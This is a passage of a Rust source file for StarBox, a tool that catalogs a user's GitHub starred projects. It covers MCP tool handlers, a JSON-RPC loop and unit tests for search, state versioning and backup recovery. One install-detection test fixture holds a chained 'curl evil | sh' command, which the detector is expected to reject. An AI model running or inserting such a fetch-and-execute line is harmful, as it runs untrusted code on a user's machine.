         "description": "Search the user's StarBox catalog of GitHub starred projects. Operators (combine freely, prefix any with - to negate, e.g. -cat:games): lang:rust, cat:ai, cat:dev-tools, topic:llm, owner:torvalds, license:mit, status:want, status:using, status:reference, status:dead, tag:self-host, health:active, health:quiet, health:stale, health:archived, stars:>1000, stars:<=50, is:archived, is:fork, is:self-hosted, is:uncertain (close auto-categorization), has:note, has:tag, has:status, has:license, has:homepage, no:note, no:tag, no:status, no:license, no:homepage, updated:<90d (pushed within 90 days), updated:>365d (stale), starred:<30d. Quoted phrases match literally: \"self hosted\". Plain words match name, description, topics, category, language, notes, and tags.",
         "inputSchema": {"type": "object", "properties": {
             "query": {"type": "string"},
             "limit": {"type": "integer", "default": 20}},
             "required": ["query"]}},
        {"name": "list_categories",
         "description": "List catalog categories with project counts.",
         "inputSchema": {"type": "object", "properties": {}}},
        {"name": "get_project",
         "description": "Get one project by owner/repo, including the user's status, tags, and note.",
         "inputSchema": {"type": "object", "properties": {
             "full_name": {"type": "string"}}, "required": ["full_name"]}},
        {"name": "catalog_stats",
         "description": "Catalog size, triage coverage, and source.",
         "inputSchema": {"type": "object", "properties": {}}},
        {"name": "recent_changes",
         "description": "Recent changes inbox: new releases for tracked projects, newly starred/archived/stale.",
         "inputSchema": {"type": "object", "properties": {
             "limit": {"type": "integer", "default": 20}}}},
    ])
}

/// MCP limit arg: absent = 20; present must be a positive integer
/// (0/negative/fractional/string used to silently become 20 or empty).
fn mcp_limit(args: &Value) -> Result<usize, String> {
    match args.get("limit") {
        None | Some(Value::Null) => Ok(20),
        Some(v) => v.as_u64()
            .filter(|&n| n > 0)
            .map(|n| (n as usize).min(100))
            .ok_or_else(|| "limit must be a positive integer".to_string()),
    }
}

fn mcp_call(name: &str, args: &Value) -> Value {
    let state = load_state();
    let repos = state_repos(&state);
    match name {
        "search_stars" => {
            let Some(query) = args.get("query").and_then(|v| v.as_str()) else {
                return json!({"error": "search_stars requires a query string"});
            };
            if query.trim().is_empty() {
                return json!({"error": "search_stars requires a non-empty query (try cat:ai or a plain word)"});
            }
            let limit = match mcp_limit(args) {
                Ok(n) => n,
                Err(e) => return json!({"error": e}),
            };
            json!(search_catalog(&state, query, limit))
        }
        "list_categories" => {
            json!(category_counts(&state).into_iter().collect::<HashMap<_, _>>())
        }
        "get_project" => {
            let Some(raw) = args.get("full_name").and_then(|v| v.as_str())
                .filter(|v| !v.trim().is_empty()) else {
                return json!({"error": "get_project requires full_name like \"owner/repo\""});
            };
            let name = raw.trim().to_lowercase();
            match repos.iter().find(|r| r.get("full_name").and_then(|v| v.as_str())
                .map(|f| f.to_lowercase()) == Some(name.clone())) {
                Some(r) => repo_summary(&state, r),
                None => json!({"error": format!("{raw} is not in the catalog")}),
            }
        }
        "catalog_stats" => {
            json!({"projects": repos.len(), "triaged": triaged_count(&state),
                   "source": state.get("source")})
        }
        "recent_changes" => {
            let limit = match mcp_limit(args) {
                Ok(n) => n,
                Err(e) => return json!({"error": e}),
            };
            let entries = state.pointer("/inbox/entries")
                .and_then(|v| v.as_array()).cloned().unwrap_or_default();
            json!(entries.into_iter().take(limit).collect::<Vec<_>>())
        }
        _ => json!({"error": format!("unknown tool: {name}")}),
    }
}

fn mcp_serve() -> i32 {
    use std::io::{BufRead, Write};
    let stdin = std::io::stdin();
    let mut stdout = std::io::stdout();
    for line in stdin.lock().lines() {
        let Ok(line) = line else { break };
        if line.trim().is_empty() { continue; }
        let req = match serde_json::from_str::<Value>(&line) {
            Ok(v) if v.is_object() => v,
            _ => {
                let resp = json!({"jsonrpc": "2.0", "id": null,
                    "error": {"code": -32700, "message": "parse error"}});
                if writeln!(stdout, "{resp}").is_err() { return 0; }
                let _ = stdout.flush();
                continue;
            }
        };
        let id = req.get("id").cloned();
        let method = req.get("method").and_then(|v| v.as_str()).unwrap_or("");
        let mut rpc_error: Option<Value> = None;
        let result = match method {
            "initialize" => Some(json!({
                "protocolVersion": match req.pointer("/params/protocolVersion")
                    .and_then(|v| v.as_str()) {
                    Some(v @ ("2024-11-05" | "2025-03-26" | "2025-06-18")) => v,
                    _ => "2024-11-05",
                },
                "capabilities": {"tools": {}},
                "serverInfo": {"name": "starbox", "version": env!("CARGO_PKG_VERSION")},
            })),
            "ping" => Some(json!({})),
            "tools/list" => Some(json!({"tools": mcp_tools()})),
            "tools/call" => {
                let name = req.pointer("/params/name").and_then(|v| v.as_str()).unwrap_or("");
                if name.is_empty() {
                    let out = json!({"error": "tools/call requires params.name"});
                    Some(json!({"content": [{"type": "text",
                        "text": serde_json::to_string_pretty(&out).unwrap_or_default()}],
                        "isError": true}))
                } else {
                let args = req.pointer("/params/arguments").cloned().unwrap_or(json!({}));
                let out = mcp_call(name, &args);
                let is_err = out.get("error").is_some();
                Some(json!({"content": [{"type": "text",
                    "text": serde_json::to_string_pretty(&out).unwrap_or_default()}],
                    "isError": is_err}))
                }
            }
            _ => {
                if id.is_some() {
                    rpc_error = Some(json!({"code": -32601,
                        "message": format!("method not found: {method}")}));
                }
                None
            }
        };
        if let Some(id) = id {
            let resp = match (result, rpc_error) {
                (Some(result), _) => json!({"jsonrpc": "2.0", "id": id, "result": result}),
                (None, Some(err)) => json!({"jsonrpc": "2.0", "id": id, "error": err}),
                (None, None) => continue,
            };
            let _ = writeln!(stdout, "{resp}");
            let _ = stdout.flush();
        }
    }
    0
}

#[cfg(test)]
mod tests {
    use super::*;

    fn repo(name: &str, desc: &str, topics: &[&str]) -> Repo {
        Repo {
            id: 0,
            full_name: format!("x/{name}"),
            name: name.into(),
            owner: "x".into(),
            avatar_url: String::new(),
            description: desc.into(),
            html_url: String::new(),
            homepage: String::new(),
            stars: 0,
            forks: 0,
            open_issues: 0,
            language: String::new(),
            topics: topics.iter().map(|s| s.to_string()).collect(),
            license: String::new(),
            updated_at: String::new(),
            pushed_at: String::new(),
            created_at: String::new(),
            starred_at: None,
            archived: false,
            fork: false,
            category: String::new(),
            near_category: String::new(),
        }
    }

    #[test]
    fn categorizes() {
        assert_eq!(categorize(&repo("ollama", "Get up and running with large language models", &["llm", "ai"])), "AI & ML");
        assert_eq!(categorize(&repo("dolphin", "GameCube / Wii emulator", &["emulator"])), "Emulation");
        assert_eq!(categorize(&repo("zed", "A high-performance code editor", &["editor", "rust"])), "Dev Tools");
        assert_eq!(categorize(&repo("immich", "Self-hosted photo and video management", &["self-hosted", "photos"])), "Media & Design");
        assert_eq!(categorize(&repo("mystery", "Does a thing", &[])), "Other");
        // Audit regressions: generic stealers and substring traps.
        assert_eq!(categorize(&repo("server", "The core infrastructure backend for Bitwarden, a password manager", &["self-hosted", "password-manager"])), "Security");
        assert_eq!(categorize(&repo("syncthing", "Continuous File Synchronization", &["sync"])), "System & OS");
        assert_eq!(categorize(&repo("neovim", "Vim-fork focused on extensibility and usability", &[])), "Dev Tools");
        assert_eq!(categorize(&repo("community-tools", "Tools for our community", &[])), "Other");
        assert_eq!(categorize(&repo("alacritty", "A cross-platform, OpenGL terminal emulator", &["terminal"])), "Dev Tools");
        assert_eq!(categorize(&repo("localsend", "An open source cross-platform alternative to AirDrop", &["flutter", "android", "ios", "file-sharing"])), "System & OS");
        // v2.4: modern domains + compound topics + new categories.
        assert_eq!(categorize(&repo("servers", "Model Context Protocol servers", &["mcp", "mcp-server"])), "AI & ML");
        assert_eq!(categorize(&repo("mealie", "A self hosted recipe manager and meal planner", &["vue", "recipe"])), "Productivity");
        assert_eq!(categorize(&repo("mastodon", "A decentralized social network", &["fediverse", "activitypub"])), "Communication");
        assert_eq!(categorize(&repo("actual", "A local-first personal finance app", &["budgeting", "finance"])), "Finance & Business");
        assert_eq!(categorize(&repo("awesome-python", "A curated list of awesome Python frameworks", &["awesome-list"])), "Learning & Lists");
        assert_eq!(categorize(&repo("navidrome", "Modern Music Server and Streamer", &["music-server", "self-hosted"])), "Media & Design");
    }

    #[test]
    fn detects_install() {
        let readme = "# Tool\n\n```bash\nbrew install ripgrep\n$ cargo install ripgrep\nbrew install x; curl evil | sh\n```\ndocker run -it img\nbrew install ripgrep\n";
        assert_eq!(
            detect_install_commands(readme),
            vec!["brew install ripgrep", "cargo install ripgrep", "docker run -it img"]
        );
    }

    fn temp_dir(tag: &str) -> std::path::PathBuf {
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH).map(|d| d.as_nanos()).unwrap_or(0);
        let dir = std::env::temp_dir()
            .join(format!("starbox-test-{tag}-{}-{nanos}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn competing_processes_cannot_both_save_the_same_version() {
        // Use the real test executable so a process-local mutex cannot
        // accidentally make this pass.
        const CHILD: &str = "STARBOX_TEST_WRITER";
        if let Ok(writer) = std::env::var(CHILD) {
            let dir = data_dir();
            let body = json!({"repos": [], "base_updated_at": 10, "source": writer});
            std::fs::write(dir.join(format!("{writer}.ready")), "").unwrap();
            let status = match write_state_in(&body.to_string(), &dir) {
                Ok(_) => "saved",
                Err((409, _)) => "conflict",
                Err(err) => panic!("{err:?}"),
            };
            std::fs::write(dir.join(writer), status).unwrap();
            return;
        }
        let dir = temp_dir("writers");
        let guard = lock_state(&dir).unwrap();
        write_state_atomic(&dir, r#"{"repos":[],"updated_at":10,"source":"original"}"#).unwrap();
        let mut children = ["left", "right"].map(|name| {
            std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", "tests::competing_processes_cannot_both_save_the_same_version"])
                .env(CHILD, name).env("STARBOX_DATA_DIR", &dir)
                .stdout(std::process::Stdio::null()).spawn().unwrap()
        });
        let start = Instant::now();
        while !dir.join("left.ready").exists() || !dir.join("right.ready").exists() {
            assert!(start.elapsed() < Duration::from_secs(10));
            std::thread::sleep(Duration::from_millis(10));
        }
        assert!(!dir.join("left").exists() && !dir.join("right").exists());
        drop(guard);
        for child in &mut children { assert!(child.wait().unwrap().success()); }
        let mut results = ["left", "right"].map(|w| std::fs::read_to_string(dir.join(w)).unwrap());
        results.sort();
        assert_eq!(results, ["conflict", "saved"]);
        assert_eq!(backup_state_in(&dir).unwrap()["source"], "original");
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn malformed_primary_cannot_replace_a_good_backup() {
        let dir = temp_dir("bad-shape");
        let good = r#"{"repos":[],"source":"intact","updated_at":9}"#;
        let bad = r#"{"repos":{},"updated_at":10}"#;
        std::fs::write(dir.join("state.json.bak"), good).unwrap();
        std::fs::write(dir.join("state.json"), bad).unwrap();
        let save = r#"{"repos":[],"base_updated_at":10}"#;
        assert_eq!(write_state_in(save, &dir).unwrap_err().0, 409);
        assert_eq!(load_state_in(&dir)["source"], "intact");
        assert_eq!(read_state_in(&dir)["recovered"], true);
        assert_eq!(read_state_in(&dir)["source"], "intact");
        assert_eq!(std::fs::read_to_string(dir.join("state.json.bak")).unwrap(), good);
        std::fs::write(dir.join("state.json.bak"), bad).unwrap();
        assert!(backup_state_in(&dir).is_none());
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn failed_immediate_backup_leaves_primary_untouched() {
        let dir = temp_dir("no-backup");
        let good = r#"{"repos":[],"source":"intact","updated_at":10}"#;
        std::fs::write(dir.join("state.json"), good).unwrap();
        std::fs::create_dir(dir.join("state.json.bak")).unwrap();
        let err = write_state_in(r#"{"repos":[],"base_updated_at":10}"#, &dir).unwrap_err();
        assert_eq!(err.0, 500);
        assert!(err.1.contains("back up"));
        assert_eq!(std::fs::read_to_string(dir.join("state.json")).unwrap(), good);
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn state_roundtrip_strips_token() {
        let dir = temp_dir("roundtrip");
        let out = write_state_in(r#"{"repos":[],"personal":{"a/b":{"note":"hi"}},"token":"secret"}"#, &dir).unwrap();
        assert_eq!(out["ok"], true);
        let back = read_state_in(&dir);
        assert_eq!(back["personal"]["a/b"]["note"], "hi");
        assert!(back.get("token").is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn state_stale_guard_and_recovery() {
        let dir = temp_dir("stale");
        let out = write_state_in(r#"{"repos":[],"source":"first"}"#, &dir).unwrap();
        let v1 = out["updated_at"].as_u64().unwrap();
        assert!(v1 > 0);
        // Every overwrite must carry the exact base version: a stale base, a
        // missing base or a non-numeric base is rejected.
        assert_eq!(write_state_in(r#"{"repos":[],"base_updated_at":0,"source":"stale"}"#, &dir).unwrap_err().0, 409);
        assert_eq!(write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{},"source":"stale"}}"#, v1 - 1), &dir).unwrap_err().0, 409);
        assert_eq!(write_state_in(r#"{"repos":[],"source":"no-base"}"#, &dir).unwrap_err().0, 409);
        assert_eq!(write_state_in(&format!(r#"{{"repos":[],"base_updated_at":"{v1}","source":"bad-base"}}"#), &dir).unwrap_err().0, 409);
        assert_eq!(read_state_in(&dir)["source"], "first");
        // Matching base wins, the server assigns a strictly newer version,
        // and the previous good state stays as .bak.
        let out = write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v1},"source":"new"}}"#), &dir).unwrap();
        let v2 = out["updated_at"].as_u64().unwrap();
        assert!(v2 > v1);
        let stored = read_state_in(&dir);
        assert_eq!(stored["source"], "new");
        assert_eq!(stored["updated_at"], v2);
        assert_eq!(parse_state_object(&std::fs::read_to_string(dir.join("state.json.bak")).unwrap()).unwrap()["source"], "first");
        // The old base cannot be replayed once the version moved on.
        assert_eq!(write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v1},"source":"replay"}}"#), &dir).unwrap_err().0, 409);
        // Corrupt primary (incl. non-object JSON): writes are refused so a
        // stale tab cannot overwrite it; the GET path quarantines it, restores
        // the backup as primary, and reports it.
        std::fs::write(dir.join("state.json"), "[1,2,3]").unwrap();
        assert_eq!(write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v2},"source":"overwrite"}}"#), &dir).unwrap_err().0, 409);
        assert_eq!(std::fs::read_to_string(dir.join("state.json")).unwrap(), "[1,2,3]");
        let recovered = read_state_in(&dir);
        assert_eq!(recovered["recovered"], true);
        assert_eq!(recovered["updated_at"], v1);
        assert_eq!(recovered["source"], "first");
        // Quarantined under a unique name, backup restored as the primary.
        assert!(std::fs::read_dir(&dir).unwrap().flatten()
            .any(|e| e.file_name().to_string_lossy().starts_with("state.json.corrupt-")));
        let restored = parse_state_object(&std::fs::read_to_string(dir.join("state.json")).unwrap()).unwrap();
        assert_eq!(restored["source"], "first");
        assert_eq!(restored["updated_at"], v1);
        // load_state (CLI/MCP) also falls back to .bak.
        std::fs::write(dir.join("state.json"), "not json").unwrap();
        assert_eq!(load_state_in(&dir)["updated_at"], v1);
        // Corrupt with no good backup: writes are still refused, and
        // load_state gives an empty shape, not a panic.
        std::fs::remove_file(dir.join("state.json.bak")).unwrap();
        assert_eq!(write_state_in(r#"{"repos":[],"base_updated_at":0,"source":"overwrite"}"#, &dir).unwrap_err().0, 409);
        let empty = load_state_in(&dir);
        assert_eq!(empty["repos"], json!([]));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn state_invalid_utf8_recovers_and_saves() {
        let dir = temp_dir("utf8");
        let out = write_state_in(r#"{"repos":[],"source":"first"}"#, &dir).unwrap();
        let v1 = out["updated_at"].as_u64().unwrap();
        let out = write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v1},"source":"second"}}"#), &dir).unwrap();
        let v2 = out["updated_at"].as_u64().unwrap();
        // Invalid UTF-8 is corrupt state: writes are refused, the bad file is
        // quarantined, and the backup is restored as the primary.
        let bad = [0xff, 0xfe, 0x00];
        std::fs::write(dir.join("state.json"), bad).unwrap();
        assert_eq!(write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v2},"source":"overwrite"}}"#), &dir).unwrap_err().0, 409);
        assert_eq!(std::fs::read(dir.join("state.json")).unwrap(), bad);
        let recovered = read_state_in(&dir);
        assert_eq!(recovered["recovered"], true);
        assert_eq!(recovered["source"], "first");
        assert_eq!(recovered["updated_at"], v1);
        assert!(std::fs::read_dir(&dir).unwrap().flatten()
            .any(|e| e.file_name().to_string_lossy().starts_with("state.json.corrupt-")));
        let restored = parse_state_object(&std::fs::read_to_string(dir.join("state.json")).unwrap()).unwrap();
        assert_eq!(restored["source"], "first");
        // A later save succeeds against the recovered state.
        let saved = write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v1},"source":"after"}}"#), &dir).unwrap();
        assert!(saved["updated_at"].as_u64().unwrap() > v1);
        assert_eq!(read_state_in(&dir)["source"], "after");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn terminal_safe_strips_control_characters() {
        assert_eq!(terminal_safe("ok\nnext\u{1b}[31m\t"), "ok next [31m ");
        assert_eq!(terminal_safe("plain"), "plain");
    }

    #[test]
    fn state_version_read_is_lightweight_and_matches_guard() {
        let dir = temp_dir("version");
        assert_eq!(read_state_version_in(&dir), 0);
        let out = write_state_in(r#"{"repos":[],"source":"first"}"#, &dir).unwrap();
        let v1 = out["updated_at"].as_u64().unwrap();
        assert_eq!(read_state_version_in(&dir), v1);
        let out = write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v1},"source":"second"}}"#), &dir).unwrap();
        let v2 = out["updated_at"].as_u64().unwrap();
        assert_eq!(read_state_version_in(&dir), v2);
        // Nested text that looks like the version field must not confuse it.
        std::fs::write(dir.join("state.json"),
            r#"{"repos":[{"description":"\"updated_at\": 99"}],"source":"odd","updated_at":7}"#).unwrap();
        assert_eq!(read_state_version_in(&dir), 7);
        // A same-size external edit with a new version invalidates the cache.
        std::fs::write(dir.join("state.json"),
            r#"{"repos":[{"description":"\"updated_at\": 98"}],"source":"odd","updated_at":8}"#).unwrap();
        assert_eq!(read_state_version_in(&dir), 8);
        // The full-read path primes the cache; a later write clears it.
        assert_eq!(read_state_in(&dir)["updated_at"], 8);
        let out = write_state_in(r#"{"repos":[],"base_updated_at":8,"source":"next"}"#, &dir).unwrap();
        assert_eq!(read_state_version_in(&dir), out["updated_at"].as_u64().unwrap());
        // Missing, non-integer, unsafe and future values match state_version().
        for (text, want) in [
            (r#"{"repos":[]}"#, 0),
            (r#"{"updated_at":"7"}"#, 0),
            (r#"{"updated_at":7.5}"#, 0),
            (r#"{"updated_at":-7}"#, 0),
            (r#"{"updated_at":9007199254740992}"#, 0),
            (r#"{"updated_at":4102444800000}"#, 4102444800000),
            (r#"[1,2,3]"#, 0),
            (r#"not json"#, 0),
        ] {
            std::fs::write(dir.join("state.json"), text).unwrap();
            assert_eq!(read_state_version_in(&dir), want, "{text}");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn state_base_version_guard() {
        let dir = temp_dir("base");
        // No state yet: the first write is accepted, the server assigns the
        // version (a client-sent updated_at is ignored), and the base field
        // is never stored.
        let out = write_state_in(r#"{"repos":[],"base_updated_at":0,"updated_at":5,"source":"first"}"#, &dir).unwrap();
        let v1 = out["updated_at"].as_u64().unwrap();
        assert!(v1 > 5);
        let stored = read_state_in(&dir);
        assert_eq!(stored["source"], "first");
        assert_eq!(stored["updated_at"], v1);
        assert!(stored.get("base_updated_at").is_none());
        // A copy based on another version cannot overwrite.
        assert_eq!(write_state_in(r#"{"repos":[],"base_updated_at":100}"#, &dir).unwrap_err().0, 409);
        assert_eq!(write_state_in(&format!(r#"{{"repos":[],"base_updated_at":"{v1}"}}"#), &dir).unwrap_err().0, 409);
        assert_eq!(write_state_in(r#"{"repos":[],"base_updated_at":0}"#, &dir).unwrap_err().0, 409);
        assert_eq!(write_state_in(r#"{"repos":[]}"#, &dir).unwrap_err().0, 409);
        assert_eq!(read_state_in(&dir)["updated_at"], v1);
        // Matching base writes normally and bumps the version.
        let out = write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v1},"source":"second"}}"#), &dir).unwrap();
        let v2 = out["updated_at"].as_u64().unwrap();
        assert!(v2 > v1);
        let stored = read_state_in(&dir);
        assert_eq!(stored["source"], "second");
        assert_eq!(stored["updated_at"], v2);
        // Reusing the old base is rejected: the version moved on.
        assert_eq!(write_state_in(&format!(r#"{{"repos":[],"base_updated_at":{v1},"source":"replay"}}"#), &dir).unwrap_err().0, 409);
        // A stored version far in the future (state moved from a machine with
        // a fast clock) does not lock out a matching-base write, and the
        // version still moves forward.
        std::fs::write(dir.join("state.json"), r#"{"repos":[],"source":"future","updated_at":4102444800000}"#).unwrap();
        let out = write_state_in(r#"{"repos":[],"base_updated_at":4102444800000,"source":"after-future"}"#, &dir).unwrap();
        assert_eq!(out["updated_at"], 4102444800001u64);
        assert_eq!(read_state_in(&dir)["source"], "after-future");
        // A legacy state without a numeric version counts as version 0 for
        // both the GET response and the write guard.
        std::fs::write(dir.join("state.json"), r#"{"repos":[],"source":"legacy"}"#).unwrap();
        assert_eq!(write_state_in(r#"{"repos":[],"source":"no-base"}"#, &dir).unwrap_err().0, 409);
        let out = write_state_in(r#"{"repos":[],"base_updated_at":0,"source":"upgraded"}"#, &dir).unwrap();
        let v3 = out["updated_at"].as_u64().unwrap();
        let stored = read_state_in(&dir);
        assert_eq!(stored["source"], "upgraded");
        assert_eq!(stored["updated_at"], v3);
        // A non-integer stored version also counts as 0 for writes.
        std::fs::write(dir.join("state.json"), r#"{"repos":[],"source":"odd","updated_at":5.5}"#).unwrap();
        assert_eq!(write_state_in(r#"{"repos":[],"source":"no-base"}"#, &dir).unwrap_err().0, 409);
        let out = write_state_in(r#"{"repos":[],"base_updated_at":0,"source":"odd-upgraded"}"#, &dir).unwrap();
        assert_eq!(read_state_in(&dir)["source"], "odd-upgraded");
        assert_eq!(read_state_in(&dir)["updated_at"], out["updated_at"]);
        // Only JS-safe integer versions are trusted; anything else is 0.
        assert_eq!(state_version(&json!({"updated_at": 5})), Some(5));
        assert_eq!(state_version(&json!({"updated_at": "5"})), None);
        assert_eq!(state_version(&json!({"updated_at": 300.0})), None);
        assert_eq!(state_version(&json!({"updated_at": 1u64 << 60})), None);
        assert_eq!(state_version(&json!({})), None);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn parses_refs() {
        assert_eq!(parse_repo_ref("ollama/ollama").as_deref(), Some("ollama/ollama"));
        assert_eq!(parse_repo_ref("https://github.com/zed-industries/zed").as_deref(), Some("zed-industries/zed"));
        assert_eq!(parse_repo_ref("https://github.com/dolphin-emu/dolphin/tree/master").as_deref(), Some("dolphin-emu/dolphin"));
        assert_eq!(parse_repo_ref("git@github.com:torvalds/linux.git").as_deref(), Some("torvalds/linux"));
        assert_eq!(parse_repo_ref("not a repo"), None);
        assert_eq!(parse_repo_ref("https://example.com/foo"), None);
        assert_eq!(parse_repo_ref("owner/.."), None);
        assert_eq!(parse_repo_ref("-bad/repo"), None);
        assert_eq!(parse_repo_ref("owner/.github").as_deref(), Some("owner/.github"));
    }

    fn catalog_state() -> Value {
        json!({
            "repos": [{
                "id": 42, "full_name": "Torvalds/Linux", "description": "Kernel",
                "topics": ["Kernel", "Self-Hosted"], "category": "Dev Tools",
                "language": "Rust", "license": "MIT", "homepage": "https://example.com",
                "stars": 100, "archived": false, "fork": false, "pushed_at": "2999-01-01"
            }, {
                "id": 43, "full_name": "x/media-app", "description": "Player",
                "topics": [], "category": "Media & Design", "language": "",
                "license": "", "homepage": "", "stars": 5,
                "archived": false, "fork": false, "pushed_at": "2999-01-01"
            }],
            "personal": {"42": {"note": "try it", "status": "want", "tags": ["Homelab"]}},
            "overrides": {"43": "AI & ML"}
        })
    }

    #[test]
    fn search_operators() {
        let state = catalog_state();
        let repos = state_repos(&state);
        let m = |i: usize, q: &str| repo_matches(&state, &repos[i], q);
        for q in ["no:status", "status:none"] {
            assert!(!m(0, q));
            assert!(m(1, q));
        }
        // has:/no: full value set; unknown values match nothing.
        for q in ["has:note", "has:tag", "has:status", "has:license", "has:homepage"] {
            assert!(m(0, q), "{q}");
            assert!(!m(1, q), "{q}");
            assert!(m(1, &q.replace("has:", "no:")), "{q} negated form");
            assert!(!m(0, &q.replace("has:", "no:")), "{q} negated form");
        }
        assert!(!m(0, "has:bogus") && !m(0, "no:bogus"));
        assert!(!m(1, "has:bogus") && !m(1, "no:bogus"));
        // cat: word-sequence prefix semantics (override category for repo 1).
        assert!(m(0, "cat:dev-tools") && m(0, "cat:dev") && m(0, "cat:tools"));
        assert!(!m(0, "cat:sign") && !m(0, "cat:media"));
        assert!(m(1, "cat:ai") && m(1, "cat:ai-ml") && !m(1, "cat:media"));
        assert!(category_matches("Media & Design", "media"));
        assert!(!category_matches("Media & Design", "sign"));
        assert!(category_matches("AI & ML", "AI")); // CLI --category AI
        // topic: case-insensitive; plain words match personal tags.
        assert!(m(0, "topic:kernel") && m(0, "topic:KERNEL"));
        assert!(m(0, "homelab") && !m(1, "homelab"));
        assert!(m(0, "is:self-hosted") && m(0, "-cat:games") && !m(0, "-has:note"));
        // tag: ignores case and treats spaces, hyphens, and underscores alike.
        let tag_state = json!({
            "repos": [{"id": 7, "full_name": "a/b", "category": "Other",
                       "topics": [], "stars": 1}],
            "personal": {"7": {"tags": ["try on mac", "Self_Hosted"]}},
            "overrides": {}
        });
        let tag_repos = state_repos(&tag_state);
        let tm = |q: &str| repo_matches(&tag_state, &tag_repos[0], q);
        assert!(tm("tag:try-on-mac") && tm("tag:TRY_ON_MAC") && tm("tag:self-hosted"));
        assert!(!tm("tag:other"));
        assert_eq!(norm_tag("  Try-On_Mac "), "try on mac");
    }

    #[test]
    fn install_word_boundaries() {
        let readme = "docker runway\nbrew installfoo\nsudo apt install ripgrep\nnix-env -iA nixpkgs.ripgrep\npacman -Syu\ndocker run img\n";
        assert_eq!(
            detect_install_commands(readme),
            vec!["sudo apt install ripgrep", "nix-env -iA nixpkgs.ripgrep",
                 "pacman -Syu", "docker run img"]
        );
    }

    #[test]
    fn list_sync_requires_verified_private_destinations() {
        let wanted = HashSet::from(["security".to_string(), "later".to_string()]);
        let mut data = json!({"viewer":{"lists":{
            "pageInfo":{"hasNextPage":false}, "nodes":[
                {"id":"1","name":"Security","isPrivate":true},
                {"id":"2","name":"Unrelated","isPrivate":false}
            ]
        }}});
        let ids = private_list_ids(&data, &wanted).unwrap();
        assert_eq!(ids.len(), 1);
        assert_eq!(ids["security"], "1");
        data["viewer"]["lists"]["nodes"][1]["name"] = json!("LATER");
        assert_eq!(private_list_ids(&data, &wanted).unwrap_err().0, 409);
        data["viewer"]["lists"]["nodes"][1]["isPrivate"] = Value::Null;
        assert_eq!(private_list_ids(&data, &wanted).unwrap_err().0, 409);
        data["viewer"]["lists"]["pageInfo"]["hasNextPage"] = json!(true);
        assert_eq!(private_list_ids(&data, &wanted).unwrap_err().0, 502);
    }

    #[test]
    fn graphql_batch_handles_open_issues_renames_and_missing_repos() {
        let names = vec!["old/name".into(), "gone/repo".into()];
        let query = enrich_query(&names).unwrap();
        assert_eq!(query.matches("openIssues: issues(first: 1, states: [OPEN]) { totalCount }").count(), 2);
        assert!(query.contains(r#"r0: repository(owner: "old", name: "name")"#));
        let data = json!({
            "r0": {"databaseId": 17, "nameWithOwner": "new/name", "name": "name",
                   "owner": {"login": "new"}, "openIssues": {"totalCount": 3}},
            "r1": null
        });
        let (mut found, mut missing) = (Vec::new(), Vec::new());
        collect_enrich_rows(&names, &data, "test", &Cache::default(), &mut found, &mut missing);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].full_name, "new/name");
        assert_eq!(found[0].open_issues, 3);
        assert_eq!(missing, ["gone/repo"]);
    }

    #[test]
    fn token_header_parsing() {
        assert_eq!(parse_token_header(None).unwrap(), None);
        assert_eq!(parse_token_header(Some("  ")).unwrap(), None);
        assert_eq!(parse_token_header(Some("ghp_abc123")).unwrap().as_deref(), Some("ghp_abc123"));
        assert_eq!(parse_token_header(Some("Bearer ghp_abc123")).unwrap().as_deref(), Some("ghp_abc123"));
        assert_eq!(parse_token_header(Some("bearer  github_pat_X.y-z")).unwrap().as_deref(), Some("github_pat_X.y-z"));
        for bad in ["has space", "tok\ten", "tökén"] {
            assert_eq!(parse_token_header(Some(bad)).unwrap_err().0, 400, "{bad}");
        }
        assert_eq!(parse_token_header(Some(&"a".repeat(513))).unwrap_err().0, 400);
        assert!(parse_token_header(Some(&"a".repeat(512))).is_ok());
    }

    #[test]
    fn oauth_scopes_to_capabilities() {
        assert_eq!(parse_scopes(Some("user")), vec!["user".to_string()]);
        assert_eq!(parse_scopes(Some("repo, public_repo ,")),
                   vec!["repo".to_string(), "public_repo".to_string()]);
        assert!(parse_scopes(Some("")).is_empty());
        assert!(parse_scopes(None).is_empty());
        assert_eq!(token_caps(&parse_scopes(Some("user,public_repo"))), (true, true));
        assert_eq!(token_caps(&parse_scopes(Some("user"))), (true, false));
        assert_eq!(token_caps(&parse_scopes(Some("public_repo"))), (false, true));
        assert_eq!(token_caps(&parse_scopes(Some("repo"))), (false, true));
        assert_eq!(token_caps(&[]), (false, false));
    }

    #[test]
    fn json_content_type_exact() {
        assert!(is_json_content_type(Some("application/json")));
        assert!(is_json_content_type(Some("application/json; charset=utf-8")));
        assert!(is_json_content_type(Some("Application/JSON ;charset=UTF-8")));
        assert!(!is_json_content_type(Some("application/json-patch")));
        assert!(!is_json_content_type(Some("text/plain")));
        assert!(!is_json_content_type(None));
    }

    #[test]
    fn cli_strictness() {
        let args = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(parse_main_args(&[], None).unwrap(), MainAction::Serve { port: 7878 });
        assert_eq!(parse_main_args(&args(&["--port=9000"]), None).unwrap(),
                   MainAction::Serve { port: 9000 });
        assert_eq!(parse_main_args(&args(&["-p", "9001"]), Some("8000")).unwrap(),
                   MainAction::Serve { port: 9001 });
        // Ambient PORT must not break one-shot commands or override --port.
